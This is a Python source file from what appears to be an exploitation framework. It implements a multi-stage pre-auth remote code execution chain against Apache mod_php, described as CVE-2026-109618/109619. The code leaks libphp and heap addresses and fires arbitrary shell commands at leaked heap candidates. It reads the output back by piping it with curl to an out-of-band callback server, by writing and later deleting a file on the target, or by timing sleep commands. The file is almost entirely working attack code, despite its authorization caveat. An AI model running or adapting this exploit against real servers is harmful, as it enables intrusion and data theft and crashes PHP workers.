        """Try stage 3 on each leaked candidate address once. Returns (ok, output, extra, mode_info)."""
        last_dur = 0.0
        for cand in self.cands:
            s_addr = cand + self.prof["s_off"]
            if self.proof_mode == "oob":
                assert self.oob_server is not None
                token = uuid.uuid4().hex
                cb_url = f"{self.oob_url_base}/{token}"
                wrapped = f"{{ {command}; }} 2>&1|curl -s -m 12 --data-binary @- {cb_url}"
                wb = wrapped.encode("utf-8")
                if len(wb) > 200:
                    raise ValueError(
                        f"OOB command wrapper is {len(wb)} bytes (>200 carrier limit); "
                        f"max inner command here is {200 - (len(wb) - len(command))} bytes. "
                        "Use --web-dir mode or shorter command.")
                last_dur = self._fire(s_addr, wb)
                data = self.oob_server.wait_for(token, timeout_s=6.0)
                if data is not None:
                    return True, data.decode("utf-8", "replace").strip(), {
                        "proof_method": "oob_http_post",
                        "cleanup": {"attempted": True, "verified_removed": True,
                                    "residual_session_id": None,
                                    "note": "Output streamed via in-memory pipe to HTTP collector; no proof file created on target."},
                        "stage3_duration_s": round(last_dur, 3),
                    }, "oob"
            elif self.proof_mode == "web":
                assert self.write_dir is not None
                fname = f"jlf_{uuid.uuid4().hex[:10]}.txt"
                target_file = f"{self.write_dir.rstrip('/')}/{fname}"
                wrapped = f"{{ {command}; }} > {target_file} 2>&1"
                wb = wrapped.encode("utf-8")
                if len(wb) > 200:
                    raise ValueError(
                        f"Web proof command wrapper is {len(wb)} bytes (>200 carrier limit). "
                        "Use a shorter write_dir or shorter command.")
                dur_fire = self._fire(s_addr, wb)
                time.sleep(0.4)
                for fpath in self._fetch_candidates(fname):
                    st, body = self.tr.get(fpath, timeout_s=10.0)
                    if st == 200 and body:
                        text_out = body.decode("utf-8", "replace").strip()
                        # Cleanup: rm -f via stage-3 on the working candidate first, re-GET to verify.
                        vst, vbody = st, body
                        verified = False
                        # Focused cleanup: retry rm -f on the KNOWN-WORKING candidate up to 4 times first,
                        # without interleaving wrong-candidate B2 sprays that perturb live workers.
                        for _try in range(4):
                            self._exec_blind(f"rm -f {target_file}", only_cands=[cand])
                            time.sleep(0.4)
                            vst, vbody = self.tr.get(fpath, timeout_s=10.0)
                            if (vst != 200) or (vbody != body):
                                verified = True
                                break
                        # Last-resort fallback only if working candidate failed all 4 attempts.
                        if not verified:
                            for cc in self.cands:
                                if cc == cand:
                                    continue
                                self._exec_blind(f"rm -f {target_file}", only_cands=[cc])
                                time.sleep(0.4)
                                vst, vbody = self.tr.get(fpath, timeout_s=10.0)
                                if (vst != 200) or (vbody != body):
                                    verified = True
                                    break
                        cleanup = {
                            "attempted": True,
                            "verified_removed": bool(verified),
                            "residual_file": None if verified else target_file,
                            "residual_session_id": None,
                            "note": (f"Temporary output file removed via RCE rm -f and HTTP re-check ({vst}); cleanup_recheck_status={vst}"
                                     if verified else
                                     f"WARNING: residual proof file may remain at {target_file}; remove manually!"),
                        }
                        return True, text_out, {
                            "proof_method": "http_fetch_output_file",
                            "proof_fetch_status": st,
                            "cleanup": cleanup,
                            "stage3_duration_s": round(dur_fire, 3),
                        }, "web"
            else:  # blind timing (multi-sample median oracle; NEVER marks rce_confirmed=True)
                wrapped = f"{{ {command}; }} >/dev/null 2>&1;sleep {int(self.sleep_s)}"
                wb = wrapped.encode("utf-8")
                if len(wb) > 200:
                    raise ValueError(f"Blind wrapper exceeds carrier limit ({len(wb)} bytes).")
                if self._blind_controls is None:
                    self._blind_controls = [self._fire(s_addr, b"true") for _ in range(3)]
                durs = [self._fire(s_addr, wb) for _ in range(5)]
                med_ctrl = statistics.median(self._blind_controls)
                med_sleep = statistics.median(durs)
                thr = max(med_ctrl, 0.5) + self.sleep_s * 0.6
                over = sum(1 for d in durs if d >= thr)
                if over >= 4 and med_sleep >= med_ctrl + self.sleep_s * 0.75:
                    return True, "", {
                        "proof_method": "blind_timing_oracle",
                        "timing_verified": True,
                        "blind_trials_s": [round(d, 3) for d in durs],
                        "blind_control_s": [round(d, 3) for d in self._blind_controls],
                        "blind_median_sleep_s": round(med_sleep, 3),
                        "blind_median_control_s": round(med_ctrl, 3),
                        "blind_timing_note": (
                            f"Timing-only indication (NOT verified RCE output): median sleep {med_sleep:.2f}s vs median control "
                            f"{med_ctrl:.2f}s, {over}/5 sleep trials >= {thr:.2f}s threshold. "
                            "Command OUTPUT was NOT read back; rce_confirmed stays False by design."),
                        "stage3_duration_s": round(med_sleep, 3),
                        "cleanup": {"attempted": False, "verified_removed": None,
                                    "note": "Blind command output discarded; no proof file written by wrapper."},
                    }, "blind"
                last_dur = med_sleep
        return False, "", {}, f"stage3 duration last={last_dur:.3f}s"

    def _exec_blind(self, command: str, only_cands: list[int] | None = None) -> bool:
        wb = command.encode("utf-8")
        if len(wb) > 200:
            return False
        for cand in (only_cands if only_cands is not None else self.cands):
            try:
                self._fire(cand + self.prof["s_off"], wb)
            except Exception:
                continue
            return True
        return False

    def run(self, command: str) -> dict[str, Any]:
        if not command or not command.strip():
            raise ValueError("Command must be non-empty")
        if "\x00" in command:
            raise ValueError("Command must not contain NUL bytes")
        if not self.opened:
            raise RuntimeError("Shell session not opened (call open() first)")

        t_start = time.monotonic()
        rounds = 2
        for rnd in range(rounds):
            ok, output, extra, info_str = self._try_run_on_candidates(command, collect=True)
            if ok:
                out = dict(extra)
                is_blind = (self.proof_mode == "blind")
                out.update({
                    "ok": True,
                    "status": "LIKELY_EXECUTED" if is_blind else "CONFIRMED",
                    "rce_confirmed": False if is_blind else True,
                    "command": command,
                    "proof": output[:8000],
                    "details": (out.get("blind_timing_note", "") + " Use --proof-mode web or oob for verified rce_confirmed=True.")
                               if is_blind else
                               f"Verified RCE via modphp-oom ({out.get('proof_method')}) on profile {self.profile_name}.",
                    "mode": self.proof_mode,
                    "libphp_base": hex(self.lib),
                    "duration_s": round(time.monotonic() - t_start, 3),
                })
                return out
            # Refresh leak once if candidates exhausted without proof (worker layout shifted or worker restarted).
            if rnd + 1 < rounds:
                self._leak_loop(max_tries=2)

        return {
            "ok": False,
            "status": "UNVERIFIED",
            "rce_confirmed": False,
            "command": command,
            "proof": "",
            "proof_method": None,
            "details": (
                f"Stage 1/2 infoleak succeeded (libphp={hex(self.lib)}) but stage-3 command proof "
                f"did not confirm on leaked chunk candidates ({info_str}). Command may have failed, "
                f"target dir not writable/fetchable, or heap S offset differs; no fake RCE reported."
            ),
            "mode": self.proof_mode,
            "libphp_base": hex(self.lib),
            "duration_s": round(time.monotonic() - t_start, 3),
        }

    def close(self) -> dict[str, Any]:
        self._holder_stop.set()
        if self._holder_thread is not None:
            try:
                self._holder_thread.join(timeout=3.0)
            except Exception:
                pass
            self._holder_thread = None
        self.tr.close_sockets(self.holders)
        self.holders = []
        if self.oob_server is not None:
            self.oob_server.close()
            self.oob_server = None
        self.opened = False
        return {"holders_closed": True, "oob_listener_closed": True}


class ModPhpOomChain(BaseChain):
    name = "modphp-oom"
    required_action = "exploit"
    description = ("Real PHP2Shell CVE-2026-109618/109619 pre-auth RCE on Apache mod_php prefork: "
                   "A1 OOM cookie-state UAF -> B1 Set-Cookie OOB leak of libphp/heap -> A2 cheap OOM -> "
                   "B2 fake zend_reference + HashTable pDestructor=zif_system (no LFI, cleanup=On OK).")
    prerequisites = [
        "Apache mod_php with prefork MPM (SAPI apache2handler) - NOT PHP-FPM or cli-server",
        "Unpatched PHP and a matching build profile (default: official php:8.4.26-apache trixie amd64 at stock 128M php.ini-production)",
        "session.upload_progress.enabled=On (PHP default); cleanup=On is fine (default)",
        "HTTP reachability to target path from this machine (chunked multipart bodies up to ~33MB per probe)",
    ]
    lab_verified = True
    notes = ("Clean-room MIT implementation of public A1/B1/A2/B2 chain. Disruptive to target PHP workers "
             "(OOM bailouts / possible worker crashes; Apache respawns them). Never use without authorization.")

    def _execute_impl(self, *, url: str, context: ChainContext, **kwargs: Any) -> ChainResult:
        try:
            return self._run_chain(url=url, context=context, **kwargs)
        except Exception as exc:
            return ChainResult(
                chain=self.name, target=url, status="FAILED",
                rce_confirmed=False, command=kwargs.get("command", "id"),
                proof="", details=f"modphp-oom parameter/execution error: {exc}",
                cleanup={"attempted": False, "verified_removed": None},
            )

    def _run_chain(self, *, url: str, context: ChainContext, **kwargs: Any) -> ChainResult:
        sh = ModPhpOomShell(
            url, context=context,
            profile=kwargs.get("profile", "official-8.4.26-apache-trixie-amd64"),
            profile_file=kwargs.get("profile_file"),
            workers=kwargs.get("workers", 150),
            proof_mode=kwargs.get("proof_mode", "auto"),
            write_dir=kwargs.get("write_dir"),
            fetch_base=kwargs.get("fetch_base"),
            fetch_url=kwargs.get("fetch_url"),
            callback_url=kwargs.get("callback_url"),
            oob_bind=kwargs.get("oob_bind"),
            sleep_s=kwargs.get("sleep_s", 4.0),
            retries=kwargs.get("retries", 4),
            oob_port=kwargs.get("oob_port", 0),
            hold_settle_s=kwargs.get("hold_settle_s", 0.0),
        )
        t0 = time.monotonic()
        try:
            info = sh.open()
            if not info.get("opened"):
                return ChainResult(
                    chain=self.name, target=url, status="PREREQ_NOT_MET",
                    rce_confirmed=False, command=kwargs.get("command", "id"),
                    proof="", details=info["details"], attempts=(0 if sh._preflight_aborted else sh.retries),
                    duration_s=time.monotonic() - t0,
                    cleanup={"attempted": False, "verified_removed": None,
                             "note": "No stage-3 executed; holders and local listeners closed."},
                    diagnostics={"proof_mode": sh.proof_mode, **(info.get("diagnostics") or {})},
                )
            cmd = kwargs.get("command", "id")
            r = sh.run(cmd)
            cl = r.get("cleanup") or {}
            return ChainResult(
                chain=self.name, target=url,
                status=r["status"], rce_confirmed=bool(r["rce_confirmed"]),
                command=cmd, proof=r.get("proof", ""), details=r["details"],
                attempts=len(sh.cands), duration_s=time.monotonic() - t0,
                cleanup=cl or {"attempted": False, "verified_removed": None},
                diagnostics={
                    "profile": sh.profile_name,
                    "proof_method": r.get("proof_method"),
                    "mode": sh.proof_mode,
                    "libphp_base": r.get("libphp_base"),
                    "leak_decoded_bytes": sh.leak_info.get("leak_decoded_bytes"),
                    "candidates_tested": len(sh.cands),
                    "stage3_duration_s": r.get("stage3_duration_s"),
                    "blind_timing_note": r.get("blind_timing_note"),
                    "timing_verified": bool(r.get("timing_verified", False)),
                    "blind_median_sleep_s": r.get("blind_median_sleep_s"),
                    "blind_median_control_s": r.get("blind_median_control_s"),
                    "oom_sent": True,
                    "persistent_webshell_written": False,
                    "worker_pinning_workers_param": sh.workers,
                },
            )
        finally:
            sh.close()
